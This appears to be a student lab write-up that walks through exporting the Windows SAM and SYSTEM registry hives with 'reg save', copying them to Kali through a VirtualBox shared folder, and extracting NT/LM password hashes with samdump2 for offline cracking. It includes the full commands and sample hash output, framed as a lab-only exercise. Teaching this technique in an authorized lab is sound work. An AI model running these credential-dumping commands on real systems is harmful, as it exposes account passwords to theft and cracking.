### AIM

To extract Windows password hashes by exporting the protected **SAM** and **SYSTEM** registry hives from an **authorized** Windows VM, transfer them to a Kali Linux machine, and use `samdump2` to retrieve the account NT/LM hashes. This exercise is for **lab/authorized** purposes only (e.g., Windows VM in VirtualBox). Do **not** perform these actions against systems you do not own or have written permission to test.

---
### PROCEDURE (step-by-step)

#### Step 1 — Dump the SAM and SYSTEM registry hives on Windows (Administrator)

1. Log into the Windows VM as an Administrator (open an elevated Command Prompt).
    
2. Export the hives to files on the C:\ drive:
    

```cmd
reg save HKLM\SAM C:\sam
reg save HKLM\SYSTEM C:\system
```

- These commands write the protected hives to `C:\sam` and `C:\system`. If you get access errors, ensure the command prompt is running as Administrator.
    

#### Step 2 — Share / Mount the Windows drive in VirtualBox

1. In VirtualBox Manager → Settings of the **Kali VM** → Shared Folders.
    
2. Add a new shared folder pointing to `C:\` (or to a specific folder containing `sam` and `system`).
    
3. Select **Auto-mount** and **Make Permanent**.
    
4. Boot Kali and confirm the share is mounted (commonly under `/mnt` or `/media/sf_<name>` depending on settings).
    

#### Step 3 — Copy hive files into Kali

1. On Kali, change to the mount point and copy the files to your home folder:
    

```bash
cd /mnt            # or the actual mount point
cp sam ~/Downloads/sam
cp system ~/Downloads/system
# or move them to a safe working directory
cd ~/Downloads
```

#### Step 4 — Extract hashes using `samdump2`

1. Ensure `samdump2` is installed (it is in many Kali images; otherwise install the package).
    
2. Run `samdump2` on the copied files and save results to a file:
    

```bash
cd ~/Downloads
samdump2 system sam > hash.txt
# view the extracted hashes
cat hash.txt
```

---

### COMMANDS (collected)

**On Windows (Admin CMD):**

```cmd
reg save HKLM\SAM C:\sam
reg save HKLM\SYSTEM C:\system
```

**On Kali (mount & copy):**

```bash
# assuming /mnt is the shared mount point
cd /mnt
cp sam /home/kali/Downloads/sam
cp system /home/kali/Downloads/system
```

**On Kali (extract hashes):**

```bash
cd ~/Downloads
samdump2 system sam > hash.txt
cat hash.txt
```

_(Optional: inspect file permissions and securely delete files after the lab.)_

---

### OUTPUT (example / expected)

**`samdump2` typical output (example format):**

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
Guest:501:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
user1:1000:aad3b435b51404eeaad3b435b51404ee:6c569aabbf7775ef8fc570e228c16b98:::
```

- Each line shows: `username:RID:LM_hash:NT_hash:...`
    
- `aad3...` indicates a blank/disabled LM hash (common on modern Windows).
    
- `hash.txt` will contain all extracted account hashes you can use for offline analysis/cracking in a lab.
    

**If `reg save` fails:**

- You may see permission errors if not elevated. Run CMD as Administrator.
    
- On some systems, registry hives are locked; `reg save` usually works under Admin. Another lab-safe approach is to use a Volume Shadow Copy or specialized tools — only in authorized scenarios.
    

---

### RESULT

- The SAM and SYSTEM hives were exported from the Windows VM and copied to Kali.
    
- `samdump2` successfully parsed the hives and produced NT/LM password hashes in `hash.txt`.
